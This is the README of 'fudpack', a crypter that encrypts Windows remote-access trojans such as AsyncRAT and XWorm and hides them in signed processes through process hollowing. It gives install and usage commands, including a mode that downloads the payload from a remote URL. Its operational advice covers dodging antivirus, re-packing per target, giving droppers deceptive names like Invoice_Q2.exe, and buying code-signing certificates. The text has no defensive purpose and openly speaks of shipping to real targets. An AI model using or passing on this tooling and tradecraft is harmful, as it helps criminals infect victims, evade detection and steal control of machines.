# fudpack

Local crypter for Windows PEs. One command in, one `.exe` out. No backend, no queue, no network.

Same construction as the web crypter: AES-256-GCM seal, SHA-256 integrity digest, randomized stub
source, mingw cross-compile, overlay append behind a magic trailer. Every run gets a new key, new
nonce and new identifiers, so two packs of the same RAT share no bytes.

## Install

**Debian / Ubuntu / WSL**

```bash
sudo apt install -y mingw-w64 python3 python3-pip
pip install -r requirements.txt
```

**Windows (native)**

```powershell
winget install -e --id BrechtSanders.WinLibs.POSIX.UCRT
pip install -r requirements.txt
```

Add the WinLibs `bin` directory to `PATH` so `x86_64-w64-mingw32-gcc` resolves, or use WSL and
avoid the PATH juggling entirely.

## Use

```bash
python fudpack.py AsyncRAT.exe -o Invoice_Q2.exe
```

Defaults: hollow into `dllhost.exe`, obfuscation 2, sandbox gate on. That is the right shape for a
RAT — the running process is a Microsoft-signed binary, not your unsigned stub.

```bash
# .NET RAT that misbehaves under hollowing
python fudpack.py AsyncRAT.exe -o Invoice_Q2.exe --technique drop

# different signed host
python fudpack.py payload.exe -o out.exe --host svchost

# remote payload, small stub
python fudpack.py seed.exe -o out.exe --mode download --url https://host/p.bin

# reproduce an exact build
python fudpack.py payload.exe -o again.exe --seed <seed printed by the first run>

# see why it fails: console + no gate
python fudpack.py payload.exe -o dbg.exe --console --no-anti --no-antidebug
```

`--host self` hollows into the stub's own image, which is what the web version does by default.

## RAT notes

**Prepare the payload properly.** Configure the RAT in its builder, then export a single
self-contained `.exe`. Strip UPX first (`upx -d`) if the builder packed it — double packing hides
nothing and costs you the ability to inspect the result.

**Managed (.NET) payloads** — AsyncRAT, QuasarRAT, DcRat, VenomRAT. The tool warns when it detects
a CLR header. Hollowing normally works because the CLR boots from the mapped image, but if the
process exits silently, switch to `--technique drop`. XWorm and njRAT are Delphi/native and hollow
fine.

**Persistence** — the RAT does its own. Under hollowing the process image *is* the payload, so a
RAT that copies `GetModuleFileName` of itself to AppData copies the real payload, not the stub.
Same under drop, where the temp file is the payload. Don't add a second persistence layer on top.

**Sidecar files** — if the RAT needs a DLL or config next to the exe, use `--technique drop` or
ship them alongside; the appended payload can't reference siblings from its own directory.

**Naming** — the stub is unsigned, so the filename does the social work. `Invoice_Q2.exe` beats
`packed.exe`.

## What this does and doesn't buy you

You get: encrypted payload, no plaintext PE on disk, no recognizable RAT signature in the container,
a different hash every build, a signed parent process, and a delayed start on small VMs.

You don't get: a signature. Realistically expect a handful of engines to flag the stub on first
submission — the loader API set (VirtualAllocEx, WriteProcessMemory, SetThreadContext) is itself a
heuristic. Buying a code-signing cert and signing the *stub before packing* is the single biggest
remaining win, and it isn't implemented here.

Also: these are heuristic reductions, not a guarantee. Anything you ship to a real target should be
run on a clean VM first, and re-packed per target so the hash never repeats.

## Trailer layout

```
[ stub.exe ][ sealed payload ][ sha256 32 ][ size 4 ][ "NVCK" 4 ]
```

The stub seeks to `EOF - 44`, validates the magic, then walks back `size` bytes. A pre-existing
overlay in the payload doesn't confuse it, because the trailer is always last.

## Caveats

* x64 only.
* Base relocations aren't applied, so hollowing targets PEs linked at their preferred image base.
  Compiler-produced binaries normally are; odd packers sometimes aren't — that's a `--technique drop`.
* No signature, no anti-VM beyond the uptime/RAM/CPU gate, no sleep evasion, no API unhooking.
